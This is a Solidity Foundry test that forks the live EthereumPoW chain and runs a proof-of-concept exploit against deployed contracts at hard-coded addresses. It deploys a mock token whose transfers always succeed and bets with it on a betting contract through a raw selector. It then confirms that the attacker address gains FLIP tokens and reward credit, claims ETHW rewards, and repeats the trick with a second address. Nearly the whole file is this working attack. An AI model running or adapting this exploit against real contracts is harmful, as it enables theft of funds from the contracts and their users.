// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Test.sol";

interface IERC20X { function balanceOf(address) external view returns(uint256); function totalSupply() external view returns(uint256); }
interface IRewardX { function rewards(address) external view returns(uint256); function claimReward() external; function rewardTime(address) external view returns(uint256); }

contract MockTokenFresh {
    mapping(address => uint256) public balanceOf;
    function transferFrom(address, address, uint256) external pure returns (bool) { return true; }
    function transfer(address, uint256) external pure returns (bool) { return true; }
}

contract FreshEthwTest is Test {
    address constant V2 = 0x877929914e9854066FC4f1d4B1db2f8b029FeB79;
    address constant E124 = 0xE124E2f50CdCcccEe8Ec30eF9408Ab6638cB1F9c;
    address constant FLIP = 0x82C0280AE03417c1dFa685a798c9Db193C922F7c;

    function setUp() public {
        vm.createSelectFork(vm.envString("ETHW_RPC"), vm.envUint("ETHW_PIN"));
    }

    function _bet(address who, address tok, uint256 amt) internal returns (bool ok, uint256 gasUsed) {
        uint256 g0 = gasleft();
        vm.prank(who, who);
        (ok,) = V2.call(abi.encodeWithSelector(bytes4(0x90062da5), tok, amt, address(0)));
        gasUsed = g0 - gasleft();
    }

    function test_freshLiveStateAndExploit() public {
        emit log_named_uint("pin block", block.number);
        emit log_named_uint("pin ts", block.timestamp);
        emit log_named_uint("pin ts mod10", block.timestamp % 10);
        emit log_named_uint("V2 ETHW", V2.balance);
        emit log_named_uint("E124 ETHW", E124.balance);
        emit log_named_uint("V2 FLIP", IERC20X(FLIP).balanceOf(V2));
        uint256 g0 = gasleft();
        MockTokenFresh mock = new MockTokenFresh();
        uint256 deployGas = g0 - gasleft();
        emit log_named_uint("MockToken deploy gas", deployGas);
        address atk = address(0xA11CE1);
        vm.deal(atk, 1 ether);
        uint256 flip0 = IERC20X(FLIP).balanceOf(atk);
        (bool ok, uint256 betGas) = _bet(atk, address(mock), 100 ether);
        require(ok, "bet failed");
        emit log_named_uint("bet gas", betGas);
        emit log_named_uint("attacker FLIP gain", IERC20X(FLIP).balanceOf(atk) - flip0);
        uint256 rw = IRewardX(E124).rewards(atk);
        emit log_named_uint("rewards[atk]", rw);
        emit log_named_uint("rewardTime[atk]", IRewardX(E124).rewardTime(atk));
        require(rw > 0, "no reward at losing residue");
        uint256 eth0 = atk.balance;
        uint256 g1 = gasleft();
        vm.prank(atk, atk);
        IRewardX(E124).claimReward();
        uint256 claimGas = g1 - gasleft();
        emit log_named_uint("claim gas", claimGas);
        emit log_named_uint("ETHW claimed", atk.balance - eth0);
        // second fresh address same timestamp -> overwrite semantics? rewardTime fresh
        address atk2 = address(0xA11CE2);
        vm.deal(atk2, 1 ether);
        (ok, betGas) = _bet(atk2, address(mock), 100 ether);
        emit log_named_uint("bet2 gas", betGas);
        emit log_named_uint("rewards[atk2]", IRewardX(E124).rewards(atk2));
        // expected formula diagnostics
        emit log_named_uint("V2 FLIP after 2 bets", IERC20X(FLIP).balanceOf(V2));
    }
}
